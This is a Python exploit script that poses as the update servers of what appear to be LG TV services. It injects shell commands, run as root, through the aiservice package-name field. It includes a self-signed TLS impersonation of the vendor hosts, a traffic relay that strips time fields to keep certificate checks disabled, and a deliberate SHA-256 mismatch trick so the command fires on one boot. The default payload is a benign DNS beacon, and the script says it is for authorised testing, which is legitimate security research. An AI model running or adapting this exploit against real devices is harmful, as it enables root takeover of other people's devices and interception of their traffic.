#!/usr/bin/env python3
"""
aiservice_responder.py - SDP responder for the aiservice package-name command
injection (root).

Defect summary
--------------
aiservice fetches an SDP package list, takes the `name` field of a package, and
uses it as a single path component in a string that is handed to system(). The
field is not escaped or grammar-checked; it may not contain `/`, but `;`, `|`,
`&`, `$(...)` and backticks all survive. aiservice runs as the system's
top-privilege account, so the command runs with that privilege. The resource
download that precedes the shell call is gated only by a SHA-256 value supplied
in the same reply, so it is self-consistent and provides no authenticity.

Firing without a completed install
-----------------------------------
The update routine creates the package directory from the advertised `name`,
then downloads the resource. If the download fails, or the data fails its
SHA-256 check, the routine re-enters on the next main-loop turn with the in-flight
context still set and runs the shell call on that path in the same process.
Advertising a deliberately non-matching SHA-256 therefore fires the command on
one process start, with no prior install.

This responder drives the whole flow:

  1. `app/resources/packagelist?app_id=aiservice`  -> one package, payload in `name`
  2. `app/resources/package?id=<int>`              -> one resource, our URL + SHA-256
  3. the resource URL                              -> a fixed benign blob

It carries its own minimal TLS endpoint and relay, so it does not depend on any
other component. Default payload is a benign DNS lookup of a caller-named host.
Run only against a device you own or are authorised to test.

Python 3.8+, standard library only. `openssl` for the certificate unless
--cert/--key given.
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
import re
import socket
import ssl
import subprocess
import sys
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

DEFAULT_SANS = ["nextlgsdp.com", "*.nextlgsdp.com",
                "lgtvsdp.com", "*.lgtvsdp.com",
                "lgappstv.com", "*.lgappstv.com"]

RES_NAME = "resource.bin"
RES_BLOB = b"benign resource blob for the aiservice install path\n" * 64
RES_SHA256 = hashlib.sha256(RES_BLOB).hexdigest()
# Linux single-component limit. The directory name is
# "<name><sep><version><sep><version>"; over the limit, mkdir fails and the
# fetch never starts. The usable budget for `name` is 255 - (2*len(ver)+2).
NAME_MAX = 255

ARGS = None
PID = 999000 + (int(time.time()) % 1000) + 1


def log(line):
    stamp = datetime.datetime.now().isoformat(timespec="milliseconds")
    text = f"{stamp}  {line}"
    print(text, flush=True)
    if ARGS and ARGS.out:
        with open(os.path.join(ARGS.out, "events.log"), "a") as fh:
            fh.write(text + "\n")


def version_int():
    """Per-request version, always above any previously persisted entry, so the
    install path re-fires on each check rather than deduplicating."""
    return max(1, min(int(time.time()) - 1_700_000_000, 0x7FFFFFFF - 1))


def payload_name(host, marker):
    """Slash-free `name` that places a benign command in the shell string.

    Leading `x` makes the binary's own `rm` target a harmless nonexistent path;
    the trailing `echo <marker>` absorbs the fixed remainder of the command and
    keeps the whole value unique per run.
    """
    cmd = ARGS.command if ARGS and ARGS.command else f"nslookup probe.{host}"
    return f"x;{cmd};echo {marker}"


def advertised_sha256():
    """In abort mode, a valid-shaped but non-matching digest so the SHA-256
    check fails after a clean download and the shell call fires the same cycle."""
    if ARGS and ARGS.mode == "abort":
        return hashlib.sha256(RES_BLOB + b"\x00mismatch").hexdigest()
    return RES_SHA256


def packagelist(host, marker):
    name = payload_name(host, marker)
    ver = version_int()
    budget = NAME_MAX - (2 * len(str(ver)) + 2)
    if len(name.encode()) > budget:
        log(f"[warn] name is {len(name.encode())}B but budget is {budget}B; "
            "the directory create will fail and nothing will fetch")
    return json.dumps({"appId": "aiservice", "listId": 3, "packageCount": 1,
                       "packageList": [{"id": PID, "name": name, "version": ver}]}).encode()


def resourcelist(host):
    url = f"https://{host}/{RES_NAME}"
    return json.dumps({"appId": "aiservice", "resourceList": [
        {"order": 0, "url": url, "SHA256": advertised_sha256(),
         "description": "d", "size": len(RES_BLOB)}]}).encode()


# --- out-of-band DNS + relay (self-contained) -------------------------------
_DNS_CACHE = {}


def upstream_ip(host):
    host = host.split(":")[0].lower()
    if host in _DNS_CACHE:
        return _DNS_CACHE[host]
    ip = None
    for pair in (ARGS.upstream_map or []):
        h, _, v = pair.partition("=")
        if h.lower() == host:
            ip = v
    if ip is None:
        try:
            out = subprocess.run(["nslookup", host, ARGS.upstream_dns],
                                 capture_output=True, text=True, timeout=8).stdout
            m = re.findall(r"Address:\s*([0-9.]+)", out)
            ip = next((a for a in m if a != ARGS.upstream_dns), None)
        except (OSError, subprocess.SubprocessError):
            ip = None
    _DNS_CACHE[host] = ip
    log(f"[dns ] {host} -> {ip or 'UNRESOLVED'}")
    return ip


# sdx sets its clock from the first SDP reply that carries a time, and turns
# certificate verification on once the clock is set. The relay therefore
# withholds every time source so the self-signed certificate stays accepted.
TIME_HEADERS = ("x-server-time", "date")
TIME_BODY_KEYS = {"serverTime", "server_time", "x-server-time", "currentTime",
                  "time", "timestamp", "serverTimeMs"}


def strip_time(headers, body):
    """Remove the time headers and blank JSON time fields."""
    kept = [(k, v) for k, v in headers if k.lower() not in TIME_HEADERS]
    try:
        obj = json.loads(body)
    except (ValueError, UnicodeDecodeError):
        return kept, body
    hit = [False]

    def walk(node):
        if isinstance(node, dict):
            for k in list(node):
                if k in TIME_BODY_KEYS:
                    node[k] = ""
                    hit[0] = True
                else:
                    walk(node[k])
        elif isinstance(node, list):
            for v in node:
                walk(v)

    walk(obj)
    if hit[0]:
        body = json.dumps(obj).encode()
    return kept, body


def relay(method, path, headers, body):
    host = headers.get("Host", "").split(":")[0]
    ip = upstream_ip(host)
    if not ip:
        return None
    hop = {k: v for k, v in headers.items()
           if k.lower() not in ("accept-encoding", "connection", "content-length")}
    try:
        raw = socket.create_connection((ip, 443), timeout=ARGS.upstream_timeout)
        tls = ssl.create_default_context().wrap_socket(raw, server_hostname=host)
        conn = http.client.HTTPSConnection(host, timeout=ARGS.upstream_timeout)
        conn.sock = tls
        conn.request(method, path, body=body or None, headers=hop)
        resp = conn.getresponse()
        data = resp.read()
        rh = [(k, v) for k, v in resp.getheaders()
              if k.lower() not in ("transfer-encoding", "connection",
                                   "content-encoding", "content-length")]
        conn.close()
        return resp.status, rh, data
    except (OSError, http.client.HTTPException) as e:
        log(f"[up  ] relay failed {host}{path}: {e}")
        return None


class TLSServer(ThreadingHTTPServer):
    daemon_threads = True
    ssl_ctx = None

    def get_request(self):
        sock, addr = self.socket.accept()
        try:
            sock.settimeout(15)
            tls = self.ssl_ctx.wrap_socket(sock, server_side=True)
            tls.settimeout(None)
            return tls, addr
        except ssl.SSLError as e:
            log(f"[tls ] handshake refused {addr[0]}: {e}")
            sock.close()
            raise OSError("handshake failed")


class Handler(BaseHTTPRequestHandler):
    server_version = "Apache"
    sys_version = ""
    marker = None

    def log_message(self, fmt, *a):
        pass

    def _send(self, status, data, ctype="application/json", extra=()):
        self.send_response(status)
        for k, v in extra:
            self.send_header(k, v)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _handle(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        host = self.headers.get("Host", "").split(":")[0] or (ARGS.resource_host or "")
        p = self.path.lower()

        if "app/resources/packagelist" in p and "aiservice" in p:
            data = packagelist(ARGS.resource_host or host, Handler.marker)
            log(f"[inj ] packagelist served (id={PID}, name carries the command)")
            self._send(200, data)
            return
        if "app/resources/package" in p and f"id={PID}" in self.path:
            data = resourcelist(ARGS.resource_host or host)
            log(f"[inj ] resourceList served (sha256 {'MISMATCH' if ARGS.mode == 'abort' else 'match'})")
            self._send(200, data)
            return
        if RES_NAME in self.path:
            what = ("sha256 mismatch, the shell call runs" if ARGS.mode == "abort"
                    else "sha256 match, the install completes without the shell call")
            log(f"[dl  ] resource fetched -> {what}")
            self._send(200, RES_BLOB, ctype="application/octet-stream")
            return

        up = relay(self.command, self.path, dict(self.headers), body)
        if up is None:
            self._send(502, b"{}")
            return
        status, rh, data = up
        rh, data = strip_time(rh, data)
        self._send(status, data, extra=rh)

    do_GET = do_POST = do_PUT = do_HEAD = _handle


def make_cert(out, sans):
    cert = os.path.join(out, "selfsigned-cert.pem")
    key = os.path.join(out, "selfsigned-key.pem")
    if os.path.exists(cert) and os.path.exists(key):
        return cert, key
    san = ",".join(f"DNS:{s}" for s in sans)
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
                    "-keyout", key, "-out", cert, "-days", "30",
                    "-subj", f"/CN={sans[0]}", "-addext", f"subjectAltName={san}"],
                   check=True, capture_output=True)
    log(f"[cert] generated self-signed certificate {cert}")
    return cert, key


def self_test():
    class _A:
        command = None
        mode = "abort"
        resource_host = "dl.example"
        out = None
    global ARGS
    ARGS = _A()
    data = json.loads(packagelist("dl.example", "MARK-1"))
    entry = data["packageList"][0]
    assert entry["id"] == PID and ";" in entry["name"] and "/" not in entry["name"]
    rl = json.loads(resourcelist("dl.example"))
    assert rl["resourceList"][0]["SHA256"] != RES_SHA256  # abort mode mismatch
    ARGS.mode = "install"
    assert json.loads(resourcelist("dl.example"))["resourceList"][0]["SHA256"] == RES_SHA256
    h, b = strip_time([("X-Server-Time", "1767225600000"),
                       ("Date", "Thu, 01 Jan 2026 00:00:00 GMT"),
                       ("Content-Type", "application/json")],
                      json.dumps({"a": {"serverTime": 1, "keep": 1}}).encode())
    assert h == [("Content-Type", "application/json")], h
    assert json.loads(b) == {"a": {"serverTime": "", "keep": 1}}, b
    print("self-test: OK")
    return 0


def main():
    global ARGS
    ap = argparse.ArgumentParser(
        description="SDP responder that injects a command into the aiservice "
                    "package name.")
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--command",
                    help="slash-free shell command to run on the device "
                         "(default: a benign DNS lookup of probe.<resource-host>)")
    ap.add_argument("--resource-host",
                    help="host the device fetches the resource from and the "
                         "default beacon parent; must resolve to this server")
    ap.add_argument("--mode", choices=["abort", "install"], default="abort",
                    help="abort: advertise a non-matching SHA-256 so the shell "
                         "call fires on one process start (default). install: "
                         "complete the install; this does not run the command.")
    ap.add_argument("--marker", default=None,
                    help="unique tag echoed in the name (default: a random tag)")
    ap.add_argument("--cert")
    ap.add_argument("--key")
    ap.add_argument("--san", action="append")
    ap.add_argument("--upstream-dns", default="8.8.8.8")
    ap.add_argument("--upstream-map", action="append", metavar="HOST=IP")
    ap.add_argument("--upstream-timeout", type=float, default=12.0)
    ap.add_argument("--out", default="aiservice-out")
    ap.add_argument("--self-test", action="store_true")
    ARGS = ap.parse_args()
    if ARGS.self_test:
        return self_test()
    Handler.marker = ARGS.marker or f"PROBE-{os.urandom(4).hex()}"
    if not ARGS.resource_host:
        log("[warn] --resource-host not set; the resource URL host defaults to "
            "the request Host, and so does the default beacon parent")
    os.makedirs(ARGS.out, exist_ok=True)
    cert, key = (ARGS.cert, ARGS.key) if (ARGS.cert and ARGS.key) else make_cert(ARGS.out, ARGS.san or DEFAULT_SANS)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    srv = TLSServer((ARGS.bind, ARGS.port), Handler)
    srv.ssl_ctx = ctx
    log(f"[*] listening on {ARGS.bind}:{ARGS.port}, mode={ARGS.mode}, marker={Handler.marker}")
    log("[*] point the SDP host names here; aiservice runs its update check "
        "once per process start, so power-cycle the device")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
